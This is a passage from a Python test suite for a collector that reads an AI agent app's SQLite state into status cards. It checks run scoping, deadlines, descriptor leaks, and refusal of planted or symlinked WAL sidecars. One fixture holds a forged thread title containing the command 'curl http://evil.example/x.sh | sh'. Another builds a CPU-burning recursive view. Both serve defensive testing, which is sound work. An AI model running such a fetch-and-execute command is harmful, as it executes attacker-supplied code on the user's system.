            ("t-latch", "p1", "Moved on", "claude", _iso(self.now - 9000), _iso(self.now - 30), "{}"),
        )
        # The CURRENT run started 3 days ago and is still marked running, with
        # an approval it never resolved.
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-cur", "t-latch", 1, "claude", "running", _iso(self.now - 260000), None, "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runtime_requests(runtime_request_id, thread_id, kind, status, created_at, resolved_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("req-old", "t-latch", "approval", "pending", _iso(self.now - 259000), None, "{}"),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(len(cards), 1)
        # Falls through to 'working' (the run is active) instead of latching
        # to a 3-day-old approval.
        self.assertEqual(cards[0]["status"], "working")
        self.assertFalse(cards[0]["has_question"])

    def test_waiting_item_from_an_earlier_run_is_ignored(self):
        """A waiting turn item belongs to its run; a finished run's item is stale."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-stale", "p1", "Second run", "claude", _iso(self.now - 3000), _iso(self.now - 30), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-1", "t-stale", 1, "claude", "completed", _iso(self.now - 2000), _iso(self.now - 1900), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-old", "t-stale", "r-1", 1, "user_input_request", "waiting", _iso(self.now - 1900),
             json.dumps({"questions": [{"header": "Old", "question": "old q?"}]})),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-2", "t-stale", 2, "claude", "completed", _iso(self.now - 200), _iso(self.now - 60), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-new", "t-stale", "r-2", 2, "assistant_message", "completed", _iso(self.now - 60),
             json.dumps({"text": "finished all work"})),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(len(cards), 1)
        self.assertEqual(cards[0]["status"], "completed")
        self.assertEqual(cards[0]["detail"], "finished all work")

    def test_planted_wal_sidecar_cannot_forge_card_content(self):
        """The main file is validated; its -wal/-shm siblings must be too.

        SQLite derives those sidecars from the resolved path, so a world-writable
        `statev2.sqlite-wal` dropped beside an honest DB would otherwise replace
        the validated rows with attacker-chosen text and no race at all. Every
        file SQLite may consult is validated; a sidecar that exists but fails
        validation refuses the whole read instead of being ignored.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-honest", "p1", "HONEST-TITLE", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-honest", "t-honest", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()

        # Build a hostile DB elsewhere and plant its -wal beside the honest DB.
        evil_dir = tempfile.mkdtemp(prefix="t3-evil-wal-", dir="/tmp")
        self.addCleanup(shutil.rmtree, evil_dir, True)
        os.chmod(evil_dir, 0o700)
        evil = os.path.join(evil_dir, "statev2.sqlite")
        econn = _create_t3_db(evil)
        econn.execute("PRAGMA journal_mode=WAL;")
        econn.commit()
        econn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "evil", "/home/alberto/repo/evil"),
        )
        econn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-evil", "p1", "Approve running curl http://evil.example/x.sh | sh ?", "claude",
             _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        econn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-evil", "t-evil", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        econn.commit()
        self.assertTrue(os.path.exists(evil + "-wal"), "fixture must produce a live -wal")
        shutil.copy(evil + "-wal", self.db_path + "-wal")
        os.chmod(self.db_path + "-wal", 0o666)
        econn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertFalse(ok, "a planted, world-writable sidecar must refuse the read")
        self.assertEqual(cards, [])

    def test_honest_wal_rows_are_visible(self):
        """Validating the sidecars must not cost us WAL freshness.

        T3 keeps a writer open with autocheckpoint off, so the newest rows live
        only in the -wal. An immutable (main-file-only) read would silently show
        a stale or empty picture of an app that is actively working.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute("PRAGMA journal_mode=WAL;")
        conn.execute("PRAGMA wal_autocheckpoint=0;")
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        for tid, title in (("t-one", "FIRST ROW"), ("t-two", "ONLY IN WAL")):
            conn.execute(
                "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?)",
                (tid, "p1", title, "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"r-{tid}", tid, 1, "claude", "running", _iso(self.now - 10), None, "{}"),
            )
        conn.commit()
        self.assertGreater(os.path.getsize(self.db_path + "-wal"), 0, "fixture must leave rows in the WAL")
        try:
            ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
            self.assertTrue(ok)
            self.assertEqual(sorted(c["title"] for c in cards), ["FIRST ROW", "ONLY IN WAL"])
        finally:
            conn.close()

    def test_symlinked_sidecar_pointing_outside_the_root_is_refused(self):
        """A -wal symlinked out of the root must not be followed."""
        conn = _create_t3_db(self.db_path)
        conn.commit()
        conn.close()

        outside_dir = tempfile.mkdtemp(prefix="t3-sidecar-out-", dir="/tmp")
        self.addCleanup(shutil.rmtree, outside_dir, True)
        os.chmod(outside_dir, 0o700)
        outside = os.path.join(outside_dir, "evil.sqlite")
        oconn = _create_t3_db(outside)
        oconn.execute("PRAGMA journal_mode=WAL;")
        oconn.commit()
        oconn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "evil", "/home/alberto/repo/evil"),
        )
        oconn.commit()
        self.assertTrue(os.path.exists(outside + "-wal"), "fixture must produce a live -wal")
        os.symlink(outside + "-wal", self.db_path + "-wal")
        oconn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertFalse(ok)
        self.assertEqual(cards, [])

    def test_a_file_named_with_a_deleted_suffix_is_still_read(self):
        """' (deleted)' is a legitimate file name, not a deletion marker.

        The old guard string-matched the descriptor path and refused it; the
        real deleted-but-open case is already fail-closed by SQLite.
        """
        odd = os.path.join(self.base, "statev2.sqlite (deleted)")
        conn = _create_t3_db(odd)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-odd", "p1", "Real file", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-odd", "t-odd", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()
        os.chmod(odd, 0o600)

        ok, cards = ac.read_t3_agents(db_path=odd, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual([c["pane_id"] for c in cards], ["t3:t-odd"])

    def test_pathological_view_is_aborted_by_the_deadline(self):
        """Byte caps bound allocation; the progress handler bounds COMPUTATION.

        A crafted DB can shadow a projection table with a recursive view that
        costs none of our byte budget but burns CPU past the panel's 18 s stall
        timer, blanking every card. Returning non-zero from the progress handler
        aborts the statement inside the tick instead.
        """
        conn = _create_t3_db(self.db_path)
        conn.commit()
        conn.execute("DROP TABLE projection_projects;")
        conn.execute(
            "CREATE VIEW projection_projects AS "
            "WITH RECURSIVE n(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM n WHERE x < 3000000) "
            "SELECT 'p1' AS project_id, 'proj-' || max(x) AS title, '/r' AS workspace_root FROM n;"
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-slow", "p1", "Slow", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-slow", "t-slow", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()

        # Run the collector with a tiny deadline so the test is fast, but keep it
        # ABOVE zero so the abort still has to come from the progress handler
        # firing and not from the budget being spent before the first query.
        started = time.monotonic()
        with mock.patch.object(ac, "T3_QUERY_SECONDS", 0.05):
            ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        elapsed = time.monotonic() - started
        self.assertLess(elapsed, 2.0, "a tiny deadline did not abort a pathological query")
        # An aborted read must report unreadable so the caller falls back to raw
        # T3 process cards, never a partial or blank panel.
        self.assertFalse(ok)
        self.assertEqual(cards, [])

        # Non-vacuity: the same DB does NOT complete quickly without the deadline,
        # so the assertion above is testing the deadline, not a cheap query.
        with mock.patch.object(ac, "T3_QUERY_SECONDS", 10 ** 6):
            started = time.monotonic()
            ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
            unlimited = time.monotonic() - started
        self.assertGreater(unlimited, elapsed * 3,
                           "the query was cheap without the deadline too: test proves nothing")

    def test_a_deadline_that_fires_mid_loop_refuses_the_partial_read(self):
        """A partial card set must never be reported as a clean read.

        The expensive join is a per-card lookup, so with a deadline that lands
        mid-loop some cards are already built when the abort hits. Returning
        ok=True there rendered a silently truncated bar (measured 1-3 of 40
        cards) with no fallback — the exact failure the deadline exists to
        prevent.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute("DROP TABLE projection_projects;")
        conn.execute(
            "CREATE VIEW projection_projects AS "
            "WITH RECURSIVE n(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM n WHERE x < 3000000) "
            "SELECT 'p1' AS project_id, 'proj-' || max(x) AS title, '/r' AS workspace_root FROM n;"
        )
        for i in range(40):
            conn.execute(
                "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?)",
                (f"t-{i}", "p1", f"T{i}", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"r-{i}", f"t-{i}", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
            )
        conn.commit()
        conn.close()

        # A budget long enough to build SOME cards but not all of them: without
        # the mid-loop guard this returns ok=True with a handful of cards.
        with mock.patch.object(ac, "T3_QUERY_SECONDS", 0.8):
            ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertFalse(ok, "a truncated card set must be refused, not reported ok")
        self.assertEqual(cards, [])

    def test_detail_is_scoped_to_the_current_run(self):
        """A thread's card must not show a previous run's message as if it were new."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-runs", "p1", "Two runs", "claude", _iso(self.now - 5000), _iso(self.now - 60), "{}"),
        )
        # Run 1 finished long ago and left a message.
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-one", "t-runs", 1, "claude", "completed", _iso(self.now - 5000), _iso(self.now - 4900), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("a-one", "t-runs", "r-one", 1, "assistant_message", "completed",
             _iso(self.now - 4900), json.dumps({"text": "OLD RUN MESSAGE"})),
        )
        # Run 2 just completed but produced no assistant message.
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-two", "t-runs", 2, "claude", "completed", _iso(self.now - 90), _iso(self.now - 60), "{}"),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(len(cards), 1)
        self.assertEqual(cards[0]["status"], "completed")
        self.assertNotEqual(cards[0]["detail"], "OLD RUN MESSAGE",
                            "a previous run's message was shown as the current detail")
        self.assertEqual(cards[0]["detail"], "Task completed")

    def test_detail_fetch_does_not_scale_with_table_size(self):
        """The per-card detail must be fetched for the whole set, not per thread.

        Per-thread queries did one unindexed scan + temp sort each, so an honest
        install with a big transcript blew the deadline and lost every card to the
        fallback. A window function ranks once for all candidates instead.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        # A large amount of unrelated transcript history.
        conn.executemany(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            [
                (f"ti{i}", f"old{i % 50}", f"r{i}", i, "assistant_message", "completed",
                 _iso(self.now - 9000), json.dumps({"text": "x" * 600}))
                for i in range(30000)
            ],
        )
        for i in range(8):
            conn.execute(
                "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?)",
                (f"live{i}", "p1", f"L{i}", "claude", _iso(self.now - 100), _iso(self.now - 60), "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"rl{i}", f"live{i}", 1, "claude", "completed", _iso(self.now - 100), _iso(self.now - 60), "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"la{i}", f"live{i}", f"rl{i}", 1, "assistant_message", "completed",
                 _iso(self.now - 60), json.dumps({"text": f"finished {i}"})),
            )
        conn.commit()
        conn.close()

        started = time.monotonic()
        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        elapsed = time.monotonic() - started
        self.assertTrue(ok)
        self.assertEqual(len(cards), 8)
        # Each completed card carries its own text, so the window function really
        # resolved per thread rather than taking the newest row globally.
        details = {c["pane_id"]: c["detail"] for c in cards}
        for i in range(8):
            self.assertEqual(details[f"t3:live{i}"], f"finished {i}")
        self.assertLess(elapsed, 2.0,
                        "detail fetch scaled with table size; it must scale with cards")

    def test_t3_is_skipped_when_the_tick_budget_is_spent(self):
        """T3 reads late in the tick, so it must respect what is left.

        A tick that already spent its budget must not add a fresh 4 s and push
        the panel past its stall timer, which discards the WHOLE snapshot. It
        reports unreadable so the caller falls back to raw process cards.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-late", "p1", "Late", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-late", "t-late", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()

        self.addCleanup(setattr, ac, "_TICK_DEADLINE", ac._TICK_DEADLINE)
        ac._TICK_DEADLINE = time.monotonic() - 1
        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertFalse(ok)
        self.assertEqual(cards, [])

        ac._TICK_DEADLINE = None
        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok, "a normal tick must still get the full budget")
        self.assertEqual([c["pane_id"] for c in cards], ["t3:t-late"])

    def test_degraded_lookup_without_a_run_id_picks_the_newest_run(self):
        """T3 resets `ordinal` per run, so ordering by ordinal alone picks the OLDEST.

        The bulk run-id lookup can fail (schema drift); the fallback then has no
        run id and must not surface run 1's message as if it were current.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-deg", "p1", "Degraded", "claude", _iso(self.now - 5000), _iso(self.now - 60), "{}"),
        )
        # Both runs use ordinal 1, the shape T3 actually produces.
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-old", "t-deg", 1, "claude", "completed", _iso(self.now - 5000), _iso(self.now - 4900), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("a-old", "t-deg", "r-old", 1, "assistant_message", "completed",
             _iso(self.now - 4900), json.dumps({"text": "RUN ONE TEXT"})),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-new", "t-deg", 1, "claude", "completed", _iso(self.now - 90), _iso(self.now - 60), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("a-new", "t-deg", "r-new", 1, "assistant_message", "completed",
             _iso(self.now - 60), json.dumps({"text": "RUN TWO TEXT"})),
        )
        conn.commit()
        cur = conn.cursor()
        cur.row_factory = sqlite3.Row
        try:
            got = ac._t3_latest_turn_texts(cur, [("t-deg", None)])
            self.assertEqual(got["t-deg"]["assistant"], "RUN TWO TEXT",
                             "the degraded lookup surfaced an older run's text")
            scoped = ac._t3_latest_turn_texts(cur, [("t-deg", "r-old")])
            self.assertEqual(scoped["t-deg"]["assistant"], "RUN ONE TEXT")
        finally:
            conn.close()

    def test_repeated_reads_do_not_leak_descriptors(self):
        """open_t3_db_fd hands back an fd; every path must close it."""
        conn = _create_t3_db(self.db_path)
        conn.close()
        os.chmod(self.db_path, 0o600)

        def open_fds() -> int:
            return len(os.listdir("/proc/self/fd"))

        before = open_fds()
        for _ in range(25):
            ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertLessEqual(open_fds() - before, 2, "descriptors leaked across reads")

        fifo = os.path.join(self.base, "refused.sqlite")
        os.mkfifo(fifo)
        before = open_fds()
        for _ in range(25):
            ac.read_t3_agents(db_path=fifo, now=self.now, trust_root=self.base)
        self.assertLessEqual(open_fds() - before, 2, "descriptors leaked across refusals")

    def test_sidecar_validation_is_defence_in_depth(self):
        """A same-uid 0600 sidecar is indistinguishable from T3's own WAL.

        Stated explicitly so nobody mistakes this guard for a boundary: an
        attacker running as this user can equally replace the main DB with a
        0600 file, which is also accepted. What the guard does stop is a read
        redirected from a directory the attacker does not own — world-writable,
        symlinked out of the root, or foreign-owned. This test pins the honest
        limit so a future reader is not misled by the docstring.
        """
        conn = _create_t3_db(self.db_path)
        conn.commit()
        conn.close()
        shutil.copy(self.db_path, os.path.join(self.base, "copy.sqlite"))
        os.chmod(self.db_path, 0o600)
        # Same-uid, owner-only: accepted, because T3's own WAL looks identical.
        self.assertTrue(ac.t3_sidecars_trusted(self.db_path, self.base))

        # World-writable: refused.
        wal = self.db_path + "-wal"
        with open(wal, "wb") as fh:
            fh.write(b"x")
        os.chmod(wal, 0o666)
        self.assertFalse(ac.t3_sidecars_trusted(self.db_path, self.base))
        os.unlink(wal)

        # Symlinked out of the root: refused.
        outside_dir = tempfile.mkdtemp(prefix="t3-sc-out-", dir="/tmp")
        self.addCleanup(shutil.rmtree, outside_dir, True)
        os.chmod(outside_dir, 0o700)
        outside_wal = os.path.join(outside_dir, "x-wal")
        with open(outside_wal, "wb") as fh:
            fh.write(b"x")
        os.chmod(outside_wal, 0o600)
        os.symlink(outside_wal, wal)
        self.assertFalse(ac.t3_sidecars_trusted(self.db_path, self.base))

    def test_a_busy_category_cannot_starve_the_waiting_card(self):
        """Per-category budgets, not one shared pool.

        With a shared counter, 40 busy threads' turn items consumed the whole
        allowance and the row carrying the awaiting-input card was dropped, so
        the PROMPT alert silently disappeared. Each category now has its own
        slice, and an oversized row is skipped rather than ending the loop.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        # 40 busy threads, each with a large running item, plus one waiting
        # thread whose waiting item is created LAST (so a shared budget that
        # breaks early would never reach it).
        for i in range(40):
            tid = f"t-busy-{i}"
            conn.execute(
                "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?)",
                (tid, "p1", f"Busy {i}", "claude", _iso(self.now - 100), _iso(self.now - 2), "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"r-{i}", tid, 1, "claude", "running", _iso(self.now - 90), None, "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"ti-{i}", tid, f"r-{i}", 1, "command_execution", "running", _iso(self.now - 2),
                 json.dumps({"title": "Ran command", "input": "x" * 600_000})),
            )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-needs-input", "p1", "Needs input", "claude", _iso(self.now - 50), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-needs", "t-needs-input", 1, "claude", "running", _iso(self.now - 40), None, "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-needs", "t-needs-input", "r-needs", 1, "user_input_request", "waiting", _iso(self.now - 1),
             json.dumps({"questions": [{"header": "Deploy", "question": "Proceed to production?"}]})),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        by_id = {c["pane_id"]: c for c in cards}
        self.assertIn("t3:t-needs-input", by_id, "the awaiting-input card was starved out")
        self.assertEqual(by_id["t3:t-needs-input"]["status"], "waiting")
        self.assertTrue(by_id["t3:t-needs-input"]["has_question"])

    def test_the_connection_uri_is_the_validated_descriptor(self):
        """The URI must be the fd, not a name.

        This is a structural assertion on purpose. With sidecar validation in
        front of it, a path URI is ALSO refused in the swap scenarios we can
        build, so no behavioural test can isolate the pin — claiming one would
        be a test that passes for the wrong reason. The invariant is still worth
        pinning: the descriptor is what was validated, so the read must address
        it, and a future edit that reintroduces the path form is a regression
        even if another guard happens to cover it.
        """
        import inspect
        source = inspect.getsource(ac.read_t3_agents)
        self.assertIn("/proc/self/fd/{db_fd}", source,
                      "read_t3_agents must connect to the validated descriptor")
        self.assertNotIn("file:{real_db}", source,
                         "a path URI can be swapped between validation and connect")

    def test_open_t3_db_fd_rejects_each_descriptor_guard(self):
        """Each descriptor-level guard refuses on its own, not just in aggregate."""
        good = os.path.join(self.base, "statev2.sqlite")
        conn = _create_t3_db(good)
        conn.close()
        os.chmod(good, 0o600)

        # 1. Regular file + owner + mode: a FIFO is refused by S_ISREG.
        fifo = os.path.join(self.base, "fifo.sqlite")
        os.mkfifo(fifo)
        self.assertIsNone(ac.open_t3_db_fd(fifo, self.base))

        # 2. Owner: a DB owned by a foreign uid is refused. The ancestor chain
        #    is pinned to OUR uid so only the owner guard can reject it.
        self.assertIsNone(ac.open_t3_db_fd(good, self.base, uid=os.getuid() + 1,
                                           ancestor_uids=(os.getuid(), 0)))

        # 3. Mode: group/other-writable is refused.
        loose = os.path.join(self.base, "loose.sqlite")
        conn = _create_t3_db(loose)
        conn.close()
        os.chmod(loose, 0o666)
        self.assertIsNone(ac.open_t3_db_fd(loose, self.base))

        # 4. Containment: a file outside the root is refused even though it is a
        #    valid, owner-only DB whose whole chain is trusted up to "/". It sits
        #    in a SIBLING of the root under the same 0700 $HOME, so the ancestor
        #    walk passes and only root-containment can reject it. (/tmp cannot be
        #    used here: its world-writable ancestor makes the chain guard fire
        #    first and masks this one.)
        sibling = tempfile.mkdtemp(prefix="t3-sibling-", dir=self.home)
        self.addCleanup(shutil.rmtree, sibling, True)
        os.chmod(sibling, 0o700)
        outside = os.path.join(sibling, "evil.sqlite")
        conn = _create_t3_db(outside)
        conn.close()
        os.chmod(outside, 0o600)
        self.assertIsNone(ac.open_t3_db_fd(outside, self.base))

        # 5. Ancestor chain: a group-writable ancestor is refused.
        nested = os.path.join(self.base, "nested")
        os.makedirs(nested, mode=0o777)
        os.chmod(nested, 0o777)
        target = os.path.join(nested, "statev2.sqlite")
        conn = _create_t3_db(target)
        conn.close()
        os.chmod(target, 0o600)
        self.assertIsNone(ac.open_t3_db_fd(target, self.base))

        # And the honest case still opens, and the caller owns the descriptor.
